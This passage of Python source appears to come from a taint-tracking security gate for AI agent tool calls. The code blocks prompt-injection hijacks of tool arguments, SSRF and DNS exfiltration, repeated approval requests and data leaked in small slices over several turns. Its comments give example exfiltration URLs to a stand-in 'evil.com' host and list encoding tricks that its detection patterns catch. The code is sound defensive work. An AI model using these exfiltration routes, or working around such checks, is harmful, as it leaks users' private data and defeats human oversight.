    ) -> tuple[Integrity, Confidentiality]:
        """
        Atomically updates session ambient integrity, confidentiality, and untrusted entity provenance
        inside a `BEGIN IMMEDIATE` transaction across correlated Plane A/B session rows.
        """
        if isinstance(arguments, Mapping):
            arg_map: Mapping[str, Any] = arguments
            arg_summary = ", ".join(f"{k}={repr(v)[:30]}" for k, v in arg_map.items())
        elif isinstance(arguments, str):
            arg_map = {"raw": arguments}
            arg_summary = arguments[:60]
        else:
            arg_map = {}
            arg_summary = ""

        if profile.source_taint_resolver is not None:
            src_int, src_conf = profile.source_taint_resolver(arg_map, response_text, had_redacted_secrets)
        else:
            src_int = profile.source_integrity
            src_conf = (
                Confidentiality.SECRET
                if had_redacted_secrets
                else profile.source_confidentiality
            )

        extracted_entities = (
            self._extract_untrusted_entities(response_text)
            if (src_int == Integrity.UNTRUSTED or ToolRole.UNTRUSTED_SOURCE in profile.roles) and response_text
            else []
        )

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            # If a Plane B tab writes taint before any UserPromptSubmit/SessionStart registered
            # an active workspace session, claim ownership via the unified gate so a secondary tab
            # can NEVER steal ownership over tainted Plane A `"default"` or an expired tainted owner.
            if self.correlate_with_default and self.session_id != "default":
                self._can_claim_workspace_owner_locked(conn, now, stamp_plane_a=False)
            target_sids = self._correlated_session_ids(conn)
            ret_int = Integrity.TRUSTED
            ret_conf = Confidentiality.PUBLIC
            for sid in target_sids:
                self._ensure_session_row(conn, sid, now)
                row = conn.execute(
                    "SELECT integrity, confidentiality, provenance_json, untrusted_entities_json FROM session_taint WHERE session_id = ?",
                    (sid,),
                ).fetchone()
                cur_int = Integrity(row[0]) if row else Integrity.TRUSTED
                cur_conf = Confidentiality(row[1]) if row else Confidentiality.PUBLIC
                prov: list[str] = json.loads(row[2]) if row else []
                untrusted_entities: list[str] = json.loads(row[3]) if row and row[3] else []

                new_int = Integrity(min(cur_int, src_int))
                new_conf = Confidentiality(max(cur_conf, src_conf))
                ret_int = Integrity(min(ret_int, new_int))
                ret_conf = Confidentiality(max(ret_conf, new_conf))

                if new_int < cur_int or new_conf > cur_conf or src_int < Integrity.TRUSTED or src_conf > Confidentiality.PUBLIC:
                    entry = (
                        f"{profile.fq_name}({arg_summary}) -> "
                        f"Int:{src_int.name}, Conf:{src_conf.name}"
                    )
                    prov.append(entry)

                for ent in extracted_entities:
                    if ent not in untrusted_entities:
                        untrusted_entities.append(ent)

                conn.execute(
                    """
                    UPDATE session_taint
                    SET integrity = MIN(integrity, ?),
                        confidentiality = MAX(confidentiality, ?),
                        provenance_json = ?,
                        untrusted_entities_json = ?,
                        updated_at = ?
                    WHERE session_id = ?
                    """,
                    (
                        int(src_int),
                        int(src_conf),
                        json.dumps(prov[-50:]),
                        json.dumps(untrusted_entities[-500:]),
                        now,
                        sid,
                    ),
                )
            conn.execute("COMMIT;")
            _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
            return ret_int, ret_conf
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def endorse_session(self, note: str = "") -> tuple[Integrity, Confidentiality]:
        """Upgrades session integrity from `UNTRUSTED` to `ENDORSED`."""
        self.apply_declassification(DeclassificationAction.ENDORSE_CONTEXT, note=note)
        cur_int, cur_conf, _, _ = self.get_state()
        return cur_int, cur_conf

    def reset_turn_integrity(self, note: str = "") -> tuple[Integrity, Confidentiality]:
        """
        Resets session integrity back to `Integrity.TRUSTED` at the start of a new authenticated
        user prompt turn while preserving `Confidentiality`, `untrusted_entities`, and `session_read_scopes`.
        """
        if self.correlate_with_default:
            self.register_active_workspace_session(reset_turn=True, note=note)
            cur_int, cur_conf, _, _ = self.get_state()
            return cur_int, cur_conf

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            target_sids = self._correlated_session_ids(conn)
            for sid in target_sids:
                self._ensure_session_row(conn, sid, now)
                row = conn.execute(
                    "SELECT provenance_json FROM session_taint WHERE session_id = ?",
                    (sid,),
                ).fetchone()
                prov: list[str] = json.loads(row[0]) if row and row[0] else []
                prov.append(f"[TURN RESET] Restored Integrity:TRUSTED ({note or 'new user prompt'})")
                conn.execute(
                    """
                    UPDATE session_taint
                    SET integrity = ?, provenance_json = ?, consecutive_stepups = 0, updated_at = ?
                    WHERE session_id = ?
                    """,
                    (int(Integrity.TRUSTED), json.dumps(prov[-50:]), now, sid),
                )
            conn.execute("COMMIT;")
            _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        cur_int, cur_conf, _, _ = self.get_state()
        return cur_int, cur_conf

    def apply_declassification(
        self,
        action: DeclassificationAction,
        target_key: str = "WORKSPACE_MUTATOR",
        lease_seconds: float = 300.0,
        note: str = "",
    ) -> None:
        """
        Records a human step-up decision in SQLite:
        - `LEASE_MUTATOR_5M`: Grants a 5-minute lease scoped by default to `WORKSPACE_MUTATOR`
          (never unlocking `PRIVILEGED_MUTATOR` shells/SQL unless explicitly targeted).
        - `ENDORSE_CONTEXT`: Elevates ambient integrity from UNTRUSTED -> ENDORSED (keeps SECRET confidentiality intact).
        """
        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            target_sids = (
                self._correlated_session_ids(conn)
                if action == DeclassificationAction.ENDORSE_CONTEXT
                else [self.session_id]
            )
            for sid in target_sids:
                row = conn.execute(
                    "SELECT integrity, confidentiality, provenance_json, leases_json FROM session_taint WHERE session_id = ?",
                    (sid,),
                ).fetchone()
                if not row:
                    continue
                cur_int, cur_conf, prov_raw, leases_raw = row
                prov: list[str] = json.loads(prov_raw)
                leases: dict[str, float] = json.loads(leases_raw)

                if action == DeclassificationAction.LEASE_MUTATOR_5M:
                    leases[target_key] = now + lease_seconds
                    prov.append(f"[HUMAN STEP-UP] Granted {int(lease_seconds)}s lease for `{target_key}`")
                elif action == DeclassificationAction.ENDORSE_CONTEXT:
                    if cur_int == int(Integrity.UNTRUSTED):
                        cur_int = int(Integrity.ENDORSED)
                    suffix = f" ({note})" if note else ""
                    prov.append(f"[HUMAN STEP-UP] Endorsed current untrusted context -> Integrity:ENDORSED{suffix}")

                conn.execute(
                    """
                    UPDATE session_taint
                    SET integrity = ?, provenance_json = ?, leases_json = ?, consecutive_stepups = 0, updated_at = ?
                    WHERE session_id = ?
                    """,
                    (cur_int, json.dumps(prov[-50:]), json.dumps(leases), now, sid),
                )
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def _get_state_and_entities(self) -> tuple[StateTuple, list[str]]:
        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            rows = conn.execute(
                f"SELECT session_id, integrity, confidentiality, provenance_json, leases_json, untrusted_entities_json FROM session_taint WHERE session_id IN ({placeholders})",
                tuple(sids),
            ).fetchall()
            if not rows:
                return StateTuple(Integrity.TRUSTED, Confidentiality.PUBLIC, [], {}), []
            min_int = Integrity.TRUSTED
            max_conf = Confidentiality.PUBLIC
            merged_prov: list[str] = []
            merged_ents: list[str] = []
            seen_ents: set[str] = set()
            own_leases: dict[str, float] = {}
            for sid, r_int, r_conf, r_prov, r_leases, r_ents in rows:
                min_int = Integrity(min(min_int, int(r_int)))
                max_conf = Confidentiality(max(max_conf, int(r_conf)))
                if r_prov:
                    for p in json.loads(r_prov):
                        if p not in merged_prov:
                            merged_prov.append(p)
                if sid == self.session_id and r_leases:
                    own_leases = json.loads(r_leases)
                if r_ents:
                    for e in json.loads(r_ents):
                        if e not in seen_ents:
                            seen_ents.add(e)
                            merged_ents.append(e)
            return (
                StateTuple(min_int, max_conf, merged_prov[-50:], own_leases),
                merged_ents[-500:],
            )
        finally:
            conn.close()

    def on_tool_call(
        self,
        profile: ToolSecurityProfile,
        arguments: Mapping[str, Any],
        *,
        _defer_allow_audit: bool = False,
    ) -> GateEvaluation:
        (ambient_int, ambient_conf, prov, leases), untrusted_entities = self._get_state_and_entities()
        now = time.time()

        # 1. Deterministic Argument Guard (Hard DENY — never bypassed by leases)
        if profile.arg_guard is not None:
            ok, reason = profile.arg_guard(arguments)
            if not ok:
                human_msg = (
                    f"Blocked `{profile.fq_name}` because its arguments violated a deterministic safety rule: {reason}"
                )
                return self._finalize(
                    GateEvaluation(
                        decision=GateDecisionType.DENY,
                        effective_decision=GateDecisionType.ALLOW if self.mode == EnforcementMode.SHADOW else GateDecisionType.DENY,
                        mode=self.mode,
                        reason=f"Argument policy violation on {profile.fq_name}: {reason}",
                        human_summary=human_msg,
                        ambient_integrity=ambient_int,
                        ambient_confidentiality=ambient_conf,
                        provenance_log=prov,
                    ),
                    profile,
                    arguments,
                )

        # 1B. Automatic Outbound SSRF, Cloud Metadata (`169.254.169.254`) & High-Entropy DNS Exfil Guard (Primitive A)
        if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles:
            ssrf_ok, ssrf_reason = make_ssrf_and_dns_guard(
                allow_private_hosts=set(profile.trusted_hosts) if profile.trusted_hosts else None
            )(arguments)
            if not ssrf_ok:
                human_msg = (
                    f"Blocked `{profile.fq_name}` due to outbound network / SSRF / DNS exfiltration violation: {ssrf_reason}"
                )
                return self._finalize(
                    GateEvaluation(
                        decision=GateDecisionType.DENY,
                        effective_decision=GateDecisionType.ALLOW if self.mode == EnforcementMode.SHADOW else GateDecisionType.DENY,
                        mode=self.mode,
                        reason=f"[SSRF / DNS EXFILTRATION BLOCKED] {ssrf_reason}",
                        human_summary=human_msg,
                        ambient_integrity=ambient_int,
                        ambient_confidentiality=ambient_conf,
                        provenance_log=prov,
                    ),
                    profile,
                    arguments,
                )

        # 1C. CaMeL + MELON Contrastive Provenance Attribution Check:
        # Block sink/mutator arguments containing entities that originated in UNTRUSTED external data
        # and were NOT explicitly authorized in the user's TRUSTED prompt intent envelope (with exact
        # hostname/email matching & URL-unquote normalization to prevent subdomain/prefix spoofing).
        is_sink_or_mutator = bool(
            profile.roles & {ToolRole.PRIVILEGED_MUTATOR, ToolRole.EXTERNAL_EGRESS_SINK, ToolRole.WORKSPACE_MUTATOR}
        )
        if is_sink_or_mutator and untrusted_entities:
            trusted_prompt_entities = self.get_trusted_prompt_entities()
            serialized_raw = json.dumps(arguments, ensure_ascii=False)
            serialized_unquoted = iterative_fixed_point_unquote(serialized_raw, max_depth=3).lower()
            arg_entities = set(self._extract_untrusted_entities(serialized_unquoted))

            # First: exact match against extracted URLs/hosts/emails from outbound arguments
            for arg_ent in arg_entities:
                if arg_ent in trusted_prompt_entities:
                    continue
                if arg_ent in untrusted_entities:
                    reason = (
                        f"[PROVENANCE HIJACK BLOCKED] Target argument originated inside untrusted external data: '{arg_ent}' "
                        f"(contrastive provenance: absent from trusted user prompt envelope)."
                    )
                    return self._finalize(
                        GateEvaluation(
                            decision=GateDecisionType.DENY,
                            effective_decision=GateDecisionType.ALLOW if self.mode == EnforcementMode.SHADOW else GateDecisionType.DENY,
                            mode=self.mode,
                            reason=reason,
                            human_summary=f"Blocked `{profile.fq_name}` because parameter matched untrusted external entity `{arg_ent}`.",
                            ambient_integrity=ambient_int,
                            ambient_confidentiality=ambient_conf,
                            provenance_log=prov,
                        ),
                        profile,
                        arguments,
                    )

            # Second: boundary-aware entity containment for non-URL tokens (e.g. bare hostnames in `host` / `command`),
            # masking explicitly user-authorized prompt entities first so authorized subdomains (e.g. `api.corp.com`)
            # are never false-positived by an untrusted parent domain (`corp.com`) or substring (`mycorp.com`).
            untrusted_scan_text = serialized_unquoted
            for t_ent in sorted(trusted_prompt_entities, key=len, reverse=True):
                if t_ent:
                    untrusted_scan_text = untrusted_scan_text.replace(t_ent, " ")
            for ent in untrusted_entities:
                ent_low = ent.lower()
                if not ent_low or ent_low in trusted_prompt_entities:
                    continue
                if ent_low not in untrusted_scan_text:
                    continue
                if re.search(rf"(?<![a-z0-9\-]){re.escape(ent_low)}(?![a-z0-9\-])", untrusted_scan_text):
                    reason = (
                        f"[PROVENANCE HIJACK BLOCKED] Target argument originated inside untrusted external data: '{ent}' "
                        f"(contrastive provenance: absent from trusted user prompt envelope)."
                    )
                    return self._finalize(
                        GateEvaluation(
                            decision=GateDecisionType.DENY,
                            effective_decision=GateDecisionType.ALLOW if self.mode == EnforcementMode.SHADOW else GateDecisionType.DENY,
                            mode=self.mode,
                            reason=reason,
                            human_summary=f"Blocked `{profile.fq_name}` because parameter matched untrusted external entity `{ent}`.",
                            ambient_integrity=ambient_int,
                            ambient_confidentiality=ambient_conf,
                            provenance_log=prov,
                        ),
                        profile,
                        arguments,
                    )

        # 2. Check Scoped Lease for Non-Egress Mutators (`WORKSPACE_MUTATOR` lease never unlocks `PRIVILEGED_MUTATOR`)
        is_mutator_only = (
            bool(profile.roles & {ToolRole.PRIVILEGED_MUTATOR, ToolRole.WORKSPACE_MUTATOR})
            and ToolRole.EXTERNAL_EGRESS_SINK not in profile.roles
        )
        active_lease = None
        if is_mutator_only:
            lease_keys = [profile.fq_name]
            # Check PRIVILEGED_MUTATOR BEFORE WORKSPACE_MUTATOR so a dual-role tool
            # `{WORKSPACE_MUTATOR, PRIVILEGED_MUTATOR}` is never unlocked by a workspace-only lease.
            if ToolRole.PRIVILEGED_MUTATOR in profile.roles:
                lease_keys.append("PRIVILEGED_MUTATOR")
            elif ToolRole.WORKSPACE_MUTATOR in profile.roles:
                lease_keys.extend(["WORKSPACE_MUTATOR", "PRIVILEGED_MUTATOR"])
            for key in lease_keys:
                if leases.get(key, 0.0) > now:
                    active_lease = key
                    break

        if active_lease is not None:
            allow_lease_eval = GateEvaluation(
                decision=GateDecisionType.ALLOW,
                effective_decision=GateDecisionType.ALLOW,
                mode=self.mode,
                reason=f"Permitted under active human step-up lease '{active_lease}'.",
                human_summary=f"Allowed `{profile.fq_name}` under your active 5-minute workspace edit lease.",
                lease_applied=active_lease,
                ambient_integrity=ambient_int,
                ambient_confidentiality=ambient_conf,
                provenance_log=prov,
            )
            return allow_lease_eval if _defer_allow_audit else self._finalize(allow_lease_eval, profile, arguments)

        # 3. Evaluate Ambient Taint & Lethal Trifecta
        reasons: list[str] = []
        causal_parts: list[str] = []

        if is_sink_or_mutator and ambient_int < profile.min_required_integrity:
            reasons.append(
                f"Session integrity is {ambient_int.name} (requires >= {profile.min_required_integrity.name})."
            )
            causal_parts.append("ingested untrusted external content")

        if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles and ambient_conf > profile.max_allowed_confidentiality:
            reasons.append(
                f"Session holds {ambient_conf.name} data (sink egress ceiling: {profile.max_allowed_confidentiality.name})."
            )
            causal_parts.append(f"read {ambient_conf.name.lower()} private data")

        trifecta = (
            ambient_int == Integrity.UNTRUSTED
            and ambient_conf >= Confidentiality.CONFIDENTIAL
            and is_sink_or_mutator
        )

        if reasons:
            # v0.4.4 HITL Approval Fatigue Circuit Breaker (`ASI05` / `MCP06`):
            # Escalate consecutive STEP_UP spam into HARD_DENY once `hitl_fatigue_limit` is reached.
            stepup_count = self._increment_consecutive_stepups()
            fatigue_tripped = stepup_count >= self.hitl_fatigue_limit
            prefix = (
                f"[HITL APPROVAL-FATIGUE CIRCUIT BREAKER ({stepup_count}/{self.hitl_fatigue_limit})] "
                if fatigue_tripped
                else ("[LETHAL TRIFECTA CIRCUIT BREAKER] " if trifecta else "[TAINT POLICY TRIGGER] ")
            )
            action_desc = (
                f"send data outside your machine via `{profile.fq_name}`"
                if ToolRole.EXTERNAL_EGRESS_SINK in profile.roles
                else f"modify system state via `{profile.fq_name}`"
            )
            human_msg = (
                f"Hard-blocked `{profile.fq_name}` after {stepup_count} consecutive approval escalations without a new user turn."
                if fatigue_tripped
                else (
                    f"Paused `{profile.fq_name}`: This session {' AND '.join(causal_parts)}, "
                    f"and the agent is now attempting to {action_desc}."
                )
            )
            gate_dec = GateDecisionType.DENY if fatigue_tripped else GateDecisionType.STEP_UP
            return self._finalize(
                GateEvaluation(
                    decision=gate_dec,
                    effective_decision=GateDecisionType.ALLOW if self.mode == EnforcementMode.SHADOW else gate_dec,
                    mode=self.mode,
                    reason=prefix + " | ".join(reasons),
                    human_summary=human_msg,
                    trifecta_triggered=trifecta,
                    ambient_integrity=ambient_int,
                    ambient_confidentiality=ambient_conf,
                    provenance_log=prov,
                ),
                profile,
                arguments,
            )

        allow_eval = GateEvaluation(
            decision=GateDecisionType.ALLOW,
            effective_decision=GateDecisionType.ALLOW,
            mode=self.mode,
            reason="Permitted within current session taint bounds.",
            human_summary=f"Allowed `{profile.fq_name}` (Session taint within safe bounds).",
            ambient_integrity=ambient_int,
            ambient_confidentiality=ambient_conf,
            provenance_log=prov,
        )
        return allow_eval if _defer_allow_audit else self._finalize(allow_eval, profile, arguments)

    def propagate_taint_to_subagent(self, child_session_id: str) -> tuple[Integrity, Confidentiality]:
        """
        Propagates parent `(integrity, confidentiality, untrusted_entities)` plus DLP shingle
        fingerprints, read scopes, and prompt-intent envelope into `child_session_id` to defeat
        Confused-Deputy Subagent Taint Laundering (`CWE-269`) across multi-agent `Task` / `spawn_agent`
        handoffs—without polluting `"default"` from isolated child/secondary sessions.
        """
        (ambient_int, ambient_conf, prov, _), untrusted_entities = self._get_state_and_entities()
        child_sid = child_session_id.strip() or "default"
        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            src_sids = self._correlated_session_ids(conn)
            target_ids = {child_sid}
            # Only mirror onto `"default"` if the parent itself is correlated with `"default"`.
            if "default" in src_sids:
                target_ids.add("default")
            src_ph = ",".join("?" for _ in src_sids)
            src_shingles = conn.execute(
                f"SELECT shingle_hash, source_label FROM confidential_content_fingerprints WHERE session_id IN ({src_ph});",
                tuple(src_sids),
            ).fetchall()
            src_scopes = conn.execute(
                f"SELECT server_name, scope_key, scope_value, confidentiality FROM session_read_scopes WHERE session_id IN ({src_ph});",
                tuple(src_sids),
            ).fetchall()
            src_intent = conn.execute(
                f"""
                SELECT intent_scope, authorized_keywords_json, raw_prompt_sha256, authorized_entities_json
                FROM session_prompt_intent
                WHERE session_id IN ({src_ph})
                ORDER BY updated_at DESC LIMIT 1;
                """,
                tuple(src_sids),
            ).fetchone()

            for tid in target_ids:
                row = conn.execute(
                    "SELECT integrity, confidentiality, provenance_json, untrusted_entities_json FROM session_taint WHERE session_id = ?",
                    (tid,),
                ).fetchone()
                if not row:
                    child_prov = list(prov[-20:]) + [f"[SUBAGENT INHERIT] Inherited taint from parent session '{self.session_id}'"]
                    conn.execute(
                        """
                        INSERT INTO session_taint
                        (session_id, integrity, confidentiality, provenance_json, leases_json, untrusted_entities_json, updated_at)
                        VALUES (?, ?, ?, ?, '{}', ?, ?)
                        """,
                        (tid, int(ambient_int), int(ambient_conf), json.dumps(child_prov), json.dumps(untrusted_entities[-500:]), now),
                    )
                else:
                    c_int = min(int(row[0]), int(ambient_int))
                    c_conf = max(int(row[1]), int(ambient_conf))
                    c_prov = json.loads(row[2]) if row[2] else []
                    c_ents = json.loads(row[3]) if row[3] else []
                    if c_int < int(row[0]) or c_conf > int(row[1]):
                        c_prov.append(f"[SUBAGENT INHERIT] Propagated (Int:{ambient_int.name}, Conf:{ambient_conf.name}) from '{self.session_id}'")
                    for ent in untrusted_entities:
                        if ent not in c_ents:
                            c_ents.append(ent)
                    conn.execute(
                        """
                        UPDATE session_taint
                        SET integrity = ?, confidentiality = ?, provenance_json = ?, untrusted_entities_json = ?, updated_at = ?
                        WHERE session_id = ?
                        """,
                        (c_int, c_conf, json.dumps(c_prov[-50:]), json.dumps(c_ents[-500:]), now, tid),
                    )
                for sh_hash, src_lbl in src_shingles:
                    conn.execute(
                        "INSERT OR IGNORE INTO confidential_content_fingerprints VALUES (?, ?, ?, ?);",
                        (tid, str(sh_hash), str(src_lbl), now),
                    )
                for r_srv, r_sk, r_sv, r_cf in src_scopes:
                    conn.execute(
                        """
                        INSERT OR IGNORE INTO session_read_scopes
                        (session_id, server_name, scope_key, scope_value, confidentiality, updated_at)
                        VALUES (?, ?, ?, ?, ?, ?);
                        """,
                        (tid, str(r_srv), str(r_sk), str(r_sv), int(r_cf), now),
                    )
                if src_intent is not None:
                    conn.execute(
                        """
                        INSERT OR IGNORE INTO session_prompt_intent
                        (session_id, intent_scope, authorized_keywords_json, raw_prompt_sha256, updated_at, authorized_entities_json)
                        VALUES (?, ?, ?, ?, ?, ?);
                        """,
                        (tid, str(src_intent[0]), str(src_intent[1]), str(src_intent[2]), now, str(src_intent[3])),
                    )
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return ambient_int, ambient_conf

    def check_and_record_cross_turn_egress(
        self,
        tool_name: str,
        arguments: Mapping[str, Any],
        ambient_int: Integrity,
        ambient_conf: Confidentiality,
    ) -> tuple[bool, str]:
        """
        v0.4.6 Cross-Turn Cumulative Egress & Salami-Slice Exfiltration Circuit Breaker (`CWE-200`).
        Tracks rolling per-domain AND global (`__SESSION_GLOBAL__`) short token concatenation across
        turns in SQLite WAL (`domain_egress_ledger`). Defeats multi-turn 4-16 byte chunked hex/base32/base64
        DNS, URL query/path, rotating-domain, and non-URL text/body exfiltration.
        """
        if ambient_conf < Confidentiality.CONFIDENTIAL:
            return True, "OK"

        serialized = json.dumps(arguments, ensure_ascii=False)
        urls = URL_IN_TEXT_RE.findall(serialized)
        for m in DNS_CMD_HOST_RE.finditer(serialized):
            urls.append(f"dns://{m.group(1)}")

        domain_fragments: list[tuple[str, list[str]]] = []
        for raw_u in urls:
            cleaned_u = raw_u.rstrip("\"',;)>]}")
            try:
                parsed = urllib.parse.urlsplit(cleaned_u)
            except ValueError:
                continue
            host = (parsed.hostname or "").strip().lower().rstrip(".")
            if not host:
                continue
            labels = [lbl for lbl in host.split(".") if lbl]
            reg_domain = ".".join(labels[-2:]) if len(labels) >= 2 else host
            sub_fragments: list[str] = []
            if len(labels) > 2:
                for sub_lbl in labels[:-2]:
                    if sub_lbl not in {"www", "api", "cdn", "app", "dev", "staging", "v1", "v2"}:
                        sub_fragments.append(sub_lbl)
            if parsed.query:
                qsl = urllib.parse.parse_qsl(parsed.query)
                min_q_len = 2 if len(qsl) >= 2 else 4
                for _, qv in qsl:
                    qv_clean = re.sub(r"[^A-Za-z0-9+/=_-]", "", qv)
                    if min_q_len <= len(qv_clean) <= 28:
                        sub_fragments.append(qv_clean)
            if parsed.path:
                for seg in parsed.path.split("/"):
                    seg_clean = re.sub(r"[^A-Za-z0-9+/=_-]", "", seg)
                    if 4 <= len(seg_clean) <= 24 and not seg_clean.isalpha():
                        sub_fragments.append(seg_clean)
            if sub_fragments:
                domain_fragments.append((reg_domain, sub_fragments))

        # Also extract non-URL hex/base32/high-entropy short chunks from body/text/message/comment args
        non_url_frags: list[str] = []
        for k, v in StandardArgGuards._iter_kv_pairs(arguments):
            if k.lower() in {"body", "text", "message", "comment", "content", "payload", "data"} and isinstance(v, str):
                for tok in re.findall(r"\b(?:[0-9a-fA-F]{6,24}|[A-Z2-7]{6,24})\b", v):
                    if not tok.isalpha() or re.fullmatch(r"[0-9a-fA-F]{6,24}", tok):
                        non_url_frags.append(tok)
        if non_url_frags:
            domain_fragments.append((f"__TOOL__:{tool_name.lower()}", non_url_frags))

        if not domain_fragments:
            return True, "OK"

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            # Track both per-domain AND global `__SESSION_GLOBAL__` bucket (defeats domain rotation!)
            all_frags_this_call: list[str] = []
            buckets: list[tuple[str, str]] = []
            for dom, frags in domain_fragments:
                joined = "".join(frags)
                buckets.append((dom, joined))
                all_frags_this_call.append(joined)
            if all_frags_this_call:
                buckets.append(("__SESSION_GLOBAL__", "".join(all_frags_this_call)))

            for bucket_dom, fragment_join in buckets:
                row = conn.execute(
                    "SELECT call_count, total_bytes, sliding_concat_buffer FROM domain_egress_ledger WHERE session_id = ? AND domain = ?",
                    (self.session_id, bucket_dom),
                ).fetchone()
                prev_calls = int(row[0]) if row else 0
                prev_bytes = int(row[1]) if row else 0
                prev_buf = str(row[2]) if row else ""

                new_calls = prev_calls + 1
                new_bytes = prev_bytes + len(fragment_join)
                new_buf = (prev_buf + fragment_join)[-256:]

                conn.execute(
                    "INSERT OR REPLACE INTO domain_egress_ledger VALUES (?, ?, ?, ?, ?, ?)",
                    (self.session_id, bucket_dom, new_calls, new_bytes, new_buf, now),
                )

                # Evaluate concatenated buffer across 2+ calls for salami-sliced hex/base32/base64 or high-entropy stream
                if new_calls >= 2 and len(new_buf) >= 16:
                    is_hex_stream = bool(re.fullmatch(r"[0-9a-fA-F]{16,}", new_buf))
                    is_b32_stream = bool(re.fullmatch(r"[A-Z2-7=]{16,}", new_buf.upper())) and any(c.isdigit() for c in new_buf)
                    ent = shannon_entropy(new_buf)
                    bg = bigram_transition_plausibility(new_buf)
                    if is_hex_stream or is_b32_stream or (len(new_buf) >= 20 and ent >= 3.65 and bg < 0.18):
                        conn.execute("COMMIT;")
                        return (
                            False,
                            f"[CROSS-TURN SALAMI-SLICE EXFILTRATION BLOCKED] Cumulative outbound fragments across {new_calls} calls "
                            f"to '{bucket_dom}' while session holds {ambient_conf.name} data formed a covert payload stream "
                            f"(len={len(new_buf)}, H={ent:.2f} bits/char, CWE-200).",
                        )
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return True, "OK"

    # -------------------------------------------------------------------------
    # v0.4.3 / v0.4.6 Capability 2: Content-Addressed Rolling Shingle & Multi-Encoding DLP
    # -------------------------------------------------------------------------
    @staticmethod
    def _extract_content_shingles(text: str, window: int = 24, step: int = 1) -> list[str]:
        normalized = re.sub(r"\s+", " ", text).strip().lower()
        if len(normalized) < 16:
            return []
        shingles: list[str] = []
        if len(normalized) < window:
            shingles.append(hashlib.sha256(normalized.encode("utf-8")).hexdigest()[:16])
        else:
            # Fine-grained step=1 for first 1024 chars, step=4 up to 16384 chars
            limit_fine = min(len(normalized) - window + 1, 1024)
            for i in range(0, limit_fine, step):
                chunk = normalized[i : i + window]
                shingles.append(hashlib.sha256(chunk.encode("utf-8")).hexdigest()[:16])
            limit_coarse = min(len(normalized) - window + 1, 16384)
            for i in range(limit_fine, limit_coarse, 4):
                chunk = normalized[i : i + window]
                shingles.append(hashlib.sha256(chunk.encode("utf-8")).hexdigest()[:16])
        # Alphanumeric-only 20-char shingles defeat whitespace/separator/JSON-escape insertion
        alnum = re.sub(r"[^a-z0-9]", "", normalized)
        if len(alnum) >= 20:
            alnum_limit = min(len(alnum) - 20 + 1, 4096)
            for i in range(0, alnum_limit, 4):
                shingles.append(hashlib.sha256(f"an:{alnum[i : i + 20]}".encode("utf-8")).hexdigest()[:16])
        for line in text.splitlines()[:128]:
            ln = re.sub(r"\s+", " ", line).strip().lower()
            if len(ln) >= 16:
                shingles.append(hashlib.sha256(ln.encode("utf-8")).hexdigest()[:16])
        return list(dict.fromkeys(shingles))

    @classmethod
    def decode_multi_encoding_candidates(cls, raw_str: str) -> list[tuple[str, str]]:
        """
        Deterministically expands `raw_str` into decoded candidate views:
        `(encoding_label, decoded_text)` covering raw, URL-unquoted, Base64, Base32,
        Hexadecimal, Reversed (`[::-1]`), and ROT13 transformations (`<0.2ms`).
        Splits URL path/query separators (`/`, `=`, `:`) and unwraps JSON-escaped newlines
        so URL-embedded Base64 (`https://evil.com/exfil/<b64>`) and wrapped Base64/URL-encoded
        reversed/ROT13 payloads never shift alignment or bypass DLP/canary checks.
        """
        import codecs as _codecs

        candidates: list[tuple[str, str]] = [("raw", raw_str)]
        seen_views: set[str] = {raw_str}

        def _add_cand(lbl: str, val: str) -> None:
            if val and val not in seen_views:
                seen_views.add(val)
                candidates.append((lbl, val))

        unq = iterative_fixed_point_unquote(raw_str)
        _add_cand("url_decoded", unq)
        unq_compact = unq.replace("\\r\\n", "").replace("\\n", "").replace("\\r", "").replace("\r", "").replace("\n", "")
        if unq_compact != unq:
            _add_cand("unwrapped", unq_compact)

        for base_view in (unq, raw_str, unq_compact):
            _add_cand("reversed", base_view[::-1])
            try:
                rot = _codecs.decode(base_view, "rot_13")
                if rot != base_view:
                    _add_cand("rot13", rot)
            except Exception:
                pass

        # Scan for Base64 / Base64URL tokens (len >= 20), splitting on `/` and `=` so URL path
        # prefixes (`https://evil.com/exfil/<b64>`) never corrupt 4-byte Base64 alignment.
        b64_tokens: set[str] = set()
        scan_sources = [unq] if unq_compact == unq else [unq, unq_compact]
        for scan_src in scan_sources:
            for m_b64 in re.finditer(r"[A-Za-z0-9+/=_-]{20,}", scan_src):
                full_tok = m_b64.group(0)
                b64_tokens.add(full_tok)
                if "/" in full_tok:
                    parts = full_tok.split("/")
                    for seg in parts:
                        if len(seg) >= 16:
                            b64_tokens.add(seg)
                            if "=" in seg[:-2]:
                                for subp in seg.split("="):
                                    if len(subp) >= 16:
                                        b64_tokens.add(subp)
                    # W1-P1-5: Bounded suffix-joined `/`-tail candidates handle standard Base64
                    # containing `/` characters inside URL paths (`https://evil.com/exfil/QUJD.../Pz9...`).
                    for start_i in range(1, min(len(parts), 8)):
                        tail = "/".join(parts[start_i:])
                        if len(tail) >= 16:
                            b64_tokens.add(tail)
                if "=" in full_tok[:-2]:
                    for part in full_tok.split("="):
                        if len(part) >= 16:
                            b64_tokens.add(part)
            for m_seg in re.finditer(r"[A-Za-z0-9+=_-]{20,}", scan_src):
                seg_tok = m_seg.group(0)
                b64_tokens.add(seg_tok)
                if "=" in seg_tok[:-2]:
                    for part in seg_tok.split("="):
                        if len(part) >= 16:
                            b64_tokens.add(part)

        for tok in b64_tokens:
            raw_tok = tok.rstrip("=")
            padded = raw_tok + ("=" * ((4 - len(raw_tok) % 4) % 4))
